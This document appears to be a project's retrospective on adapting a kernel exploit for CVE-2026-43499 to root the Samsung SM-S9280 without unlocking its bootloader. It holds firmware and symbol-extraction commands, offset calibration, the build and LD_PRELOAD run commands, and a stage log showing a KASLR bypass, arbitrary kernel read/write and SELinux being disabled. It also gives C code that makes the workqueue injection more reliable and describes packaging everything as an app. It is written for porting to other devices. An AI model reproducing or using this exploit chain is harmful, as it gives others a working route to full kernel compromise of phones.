# S9280 Bootloader-Unlock-Free Root Adaptation Process (Full Retrospective)

> This document is a complete methodological retrospective on adapting CVE-2026-43499 to the SM-S9280 (mainland China DZF2).
> Intended for readers who want to port this approach to other devices/firmware.
> All commands are from the actual process.

---

## Overview: adaptation = information gathering → calibration → verification → troubleshooting

```
Stage 0 Recon      Identify target/reference/firmware and assess feasibility
Stage 1 Extraction Firmware → boot → kernel → recover symbol-bearing ELF
Stage 2 Calibration Compare symbols against reference target and generate target.h
Stage 3 Verification Run the exploit chain stage by stage on device
Stage 4 Troubleshooting Handle device-specific environment issues
Stage 5 Integration Root persistence + KernelSU
Stage 6 Packaging   Build the app
```

---

## Stage 0: Information gathering

**Target information** (determines whether the approach is feasible):
- Model/firmware: SM-S9280 CHC, S9280ZCS6DZF2, kernel `6.1.145-android14-11-3254743`
- Platform codename: e3q (shared across the S24 series, Snapdragon 8 Gen 3)

**Find a reference** (avoids about 80% of the work of reverse-engineering from scratch):
- A successful exploit for S928U1 DZF2 on the same platform (e3q) already exists (RMG project)
- With a reference project, adaptation becomes "**compare differences and correct constants**"

**Assessment points**:
- The exploit targets GKI 6.1 kernels. Build numbers for same-generation firmware (DZF2/DZE2) are close → small symbol differences
- Different build numbers (33419968 vs 3254743) → some symbol offsets may change; verify each symbol individually

---

## Stage 1: Firmware and kernel extraction

### 1.1 Download firmware (samloader)

```sh
# SAMFW firmware package: AP / BL / CP / CSC
python samloader download -m SM-S9280 -r CHC -v S9280ZCS6DZF2 -t <firmware-directory>
```

### 1.2 Extract boot and kernel

```sh
# Extract the boot partition from the AP firmware (about 9 GB)
# AP is an LZ4 tar archive; extract by entry offset (implemented in local script repack_kernel.sh)

# Decompress the boot partition
lz4 -d boot_dzf2.img.lz4 boot_dzf2.img        # 22MB → 100MB
# Unpack boot with magiskboot (produces kernel + ramdisk)
tools/magiskboot unpack boot_dzf2.img
# The kernel itself may still be LZ4-compressed
tools/magiskboot decompress kernel kernel_dzf2_raw   # → 38MB raw kernel
```

### 1.3 Recover the symbol-bearing ELF (critical step)

The original kernel is a compressed zImage with no ELF structure. Use **vmlinux-to-elf** (a
GitHub project) to recover an ELF with symbol names that can be disassembled from the raw kernel bytes:

```sh
python3 vmlinux-to-elf/vmlinux-to-elf kernel_dzf2_raw vmlinux_dzf2.elf
```

Output: a 43MB ELF; use `llvm-nm` for symbol names and `llvm-objdump` for disassembly.

**Why this matters**: all subsequent offsets (kmalloc_caches, workqueue, selinux, etc.) are located and verified in
this ELF, which is the "source of truth" for the adaptation.

---

## Stage 2: Calibration — compare symbols individually and generate target.h

### 2.1 Locate key symbols in the ELF

```sh
llvm-nm vmlinux_dzf2.elf | grep -E "kmalloc_caches|init_task|pipe_fcntl"
# ffffffc00976cbb8 D kmalloc_caches
# ffffffc00a24f8c0 d init_task
# ffffffc0083b1e18 t pipe_fcntl
```

### 2.2 Compare against the reference (S928U1 target.h)

The reference project `fusion-s24u/src/targets/e3q-S928USQS6DZF2/target.h` contains the full set of constants.
Compare 17 key symbols one by one:

```
P0-stage symbols: 16/17 match exactly (phys_offset, kernel_phys_load, init_task, root_tg...)
Only difference: kmalloc_caches
  S928U1: 0x176c6f8
  S9280:  0x176cbb8   ← must be corrected
```

### 2.3 Generate S9280 target.h

Copy the reference target.h → update the `kmalloc_caches` offset → create the `e3q-S9280ZCS6DZF2/` target directory.

> Lesson: applying US offsets directly, as some "universal tools" do, caused all 16/16 attempts on the mainland China model to fail during memory preparation.
> **Always use symbols looked up in your own device's ELF as the authority**.

### 2.4 Generate the KASLR slide fingerprint

```sh
perl generate_p0_fingerprint.pl kernel_dzf2_raw 0x1f0000 p0_fingerprint_dzf2.h
# 32 lines × 8 qwords; all 32/32 matched on the device
```

---

## Stage 3: Build the payload and verify stage by stage

### 3.1 Build

```sh
cd fusion-s24u
ANDROID_NDK_HOME=.../android-ndk-r29 TARGET=e3q-S9280ZCS6DZF2 make stable
# Produces cve-2026-43499-app.stable.so (104128B, size-limited)
```

### 3.2 Running on the device (LD_PRELOAD technique)

```sh
adb shell 'cd /data/local/tmp && \
  EXPLOIT_ATTEMPTS=24 P0_ATTEMPT_TIMEOUT_SEC=45 EXPLOIT_ATTEMPT_TIMEOUT_SEC=120 \
  CVE43499_ROOT_HELPER=/data/local/tmp/cve-2026-43499-root \
  LD_PRELOAD=/data/local/tmp/cve-2026-43499 \
  /system/bin/sh -c true'
```

- `LD_PRELOAD` runs the exploit as a constructor when sh starts (uid 2000 shell domain, permissive SELinux)
- 24 attempts; automatically retry each failure

### 3.3 Log stage map (how far verification got)

```
[+] slide-kaslr-ok          ← KASLR slide recovered ✓ (expected after 32/32 fingerprint matches)
[*] fresh physrw pipe page  ← pipe memory prepared ✓
[*] mmm leaked=... object_index=N   ← mm_struct leaked ✓ (bank layout)
[*] sk_buff reclaim sends=16/16     ← SKB reclaimed ✓
[*] kernel page prepare ...         ← controllable kernel page ✓
[*] app fops slide route ...        ← fops route (probabilistic trigger)
[*] stage=verifying-kernel-access   ← CFI verified ✓
[*] cfi write/read ret=35           ← arbitrary read/write ✓
[*] pipe caches ... selected=...    ← kmalloc cache located ✓
[*] phys step pipe probe found=1    ← pipe_buffer located ✓
[*] root direct start uid=2000      ← root stage started
[*] root umh queued ...             ← work injected into workqueue
[*] root umh result ... socket=1    ← ★ root successful
[+] exploit completed
```

**Probabilistic behavior**: `app fops slide attempt triggered=0/1` depends on a race and may fail;
the official S928U1 verification also succeeded only on "attempt 4/24 of the second round."

---

## Stage 4: Troubleshooting notes (the core value of this project)

### Pitfall 1: F_SETPIPE_SZ EPERM — quota contamination

**Symptom**: `F_SETPIPE_SZ 128KB → EPERM` while the exploit prepares pipes; all 24 attempts fail.

**Investigation**:
1. Suspected Samsung had changed the kernel limit → disassembled `pipe_fcntl` and checked it instruction by instruction
   ```sh
   llvm-objdump -d --start-address=0xffffffc0083b1e18 --stop-address=0xffffffc0083b2000 vmlinux_dzf2.elf
   ```
   Conclusion: **fully standard logic** (soft=16384 pages, max=1MB, no patches)
2. Wrote `pipe_test` and stress-tested on the device: one pipe with 256 slots worked, but 261 pipes
   with 32 slots each reached EPERM — inconsistent with the 16384-page quota (should allow 512)
3. Inferred that ~7700 pages were already in use → inspected uid 2000 processes
   ```sh
   for p in /proc/[0-9]*; do [ "$(stat -c %u $p)" = 2000 ] && echo "$p $(ls $p/fd | wc -l)"; done
   ```
4. **Found the culprit**: a leftover `cve43499-hold` process held 480 expanded pipes (the exploit's
   keeper child process, not cleaned up after its parent died) → after killing it, the stress test passed 400/400

**General lesson**: when a previous failed exploit attempt has "contaminated" the environment, check for leftover processes with the same uid before suspecting the kernel.

### Pitfall 2: worklist race — orphaned work as a time bomb

**Symptom**: after `root umh queued` in the root stage, the phone randomly panics and reboots within minutes;
sometimes the exploit has already succeeded (root obtained), but the reboot still occurs.

**Forensics** (key skill: read last_kmsg):
```sh
adb shell cat /proc/last_kmsg   # Previous crash's kernel log (readable by system:log)
```
Crash backtrace:
```
list_del corruption. next->prev should be ..., but was ...
kernel BUG at lib/list_debug.c:64!
__list_del_entry_valid ← try_to_grab_pending ← __cancel_work_timer
← cancel_work_sync ← dsi_ctrl_transfer_prepare [msm_drm]   ← display driver!
```

**Root cause**: when the exploit injects forged work into the `system_unbound` pool worklist, if the display driver
(DSI, using the same pool) concurrently queues real work, the exploit's overwrite of the list head turns the real work
into an "orphan" (PENDING but detached from the list) → the next time it is cancelled, `__list_del_entry_valid` triggers
a BUG. Screen on = display driver active = collision is inevitable.

**Fix**: **immediately recheck that the worklist is still empty** before injection; if real work occupied it in the meantime, roll back
the counters and abandon this attempt:
```c
uint64_t re_next = root_read64(fd, worklist);
uint64_t re_prev = root_read64(fd, worklist + sizeof(uint64_t));
if (re_next != worklist || re_prev != worklist) {
    // Roll back inflight/nr_active/refcnt, return 0
}
```
Combined with "turning the screen off during execution" (silencing the display driver), this virtually eliminates the crash source.

**General lesson**: before "injecting into a shared kernel structure", confirm it is idle, recheck before injection,
and roll back on failure — this shortened the race window from 10 physrw operations to 2.

### Pitfall 3: SELinux state changes back and forth

- The exploit's SELinux write (set to 0) takes effect in the root stage → device is Permissive
- After ksud late-load succeeds, it **restores Enforcing** (KernelSU's default behavior) → su socket disconnects
- This is not a failure: root is managed by KernelSU Manager afterwards

### Pitfall 4: module selection

- The standard GKI `android14-6.1_kernelsu.ko` can be loaded on the mainland China model (version 32525, ioctl verification passed)
- The RMG reference uses a **kdp-patched** variant (bypassing Samsung KDP/RKP/DEFEX); the standard version is currently
  stable on the mainland China model, with kdp as an alternative (must be rebuilt for the device's vermagic)

---

## Stage 5: root persistence and KernelSU

### su_daemon architecture (the root helper supports both su daemon and client modes)

```
--umh <uid>   ← Launched by UMH as root; listens on /data/local/tmp/temp_su.sock
                (checks SO_PEERCRED uid; only allows shell to connect)
Client mode   ← Connects to socket → forks to execute commands as root
  --late-load  ← Special command: unshare + bind mount ksud to logcat + exec
                 ksud late-load --ephemeral → load kernelsu.ko → ioctl verification
```

**Key pitfall**: do not run `ksud late-load` directly from shell (not root; rename /data/adb fails).
It must go **through the daemon**: `cve-2026-43499-root --late-load`.

### Manager verification

- Install KernelSU Manager v3.2.5 (versionCode 32525 matches the driver)
- On first launch it may show "Not installed" → **force stop and reopen** → "Working \<LKM\> [Jailbreak mode]"

---

## Stage 6: App packaging

- Shizuku provides execution capability in the shell domain
- Bundled in assets: payload(.so) / root helper / ksud
- Log polling: read process output every 500ms, append incrementally (merge partial lines), add stage markers
- Completion criteria: `exploit completed` + `retval=0 socket=1` / `done=1 root=1`

---

## Appendix: reusable debugging commands

```sh
# Locate symbols
llvm-nm vmlinux_dzf2.elf | grep <symbol>

# Disassemble to verify kernel logic (check for vendor patches)
llvm-objdump -d --start-address=<addr> --stop-address=<addr> vmlinux_dzf2.elf

# Read the previous crash log
adb shell cat /proc/last_kmsg

# KernelSU driver probe (reboot-magic ioctl)
adb push ksu_test /data/local/tmp && adb shell /data/local/tmp/ksu_test

# Extract UI text with UI automation (works without root)
adb shell uiautomator dump /data/local/tmp/ui.xml && cat /data/local/tmp/ui.xml
```

## Conclusion

Porting a "verified reference exploit" to new firmware is essentially **symbol calibration + troubleshooting the device environment**.
Symbol calibration relies on vmlinux-to-elf + item-by-item comparison; environment troubleshooting follows "first gather evidence (last_kmsg/stress tests),
then identify the cause (leftover processes/concurrent objects), then fix it (recheck/rollback)". Do these two things thoroughly,
and the rest is walking through the chain using the log stage map.

---

> Return to [Documentation index](README.md) · [root README](../README.md)
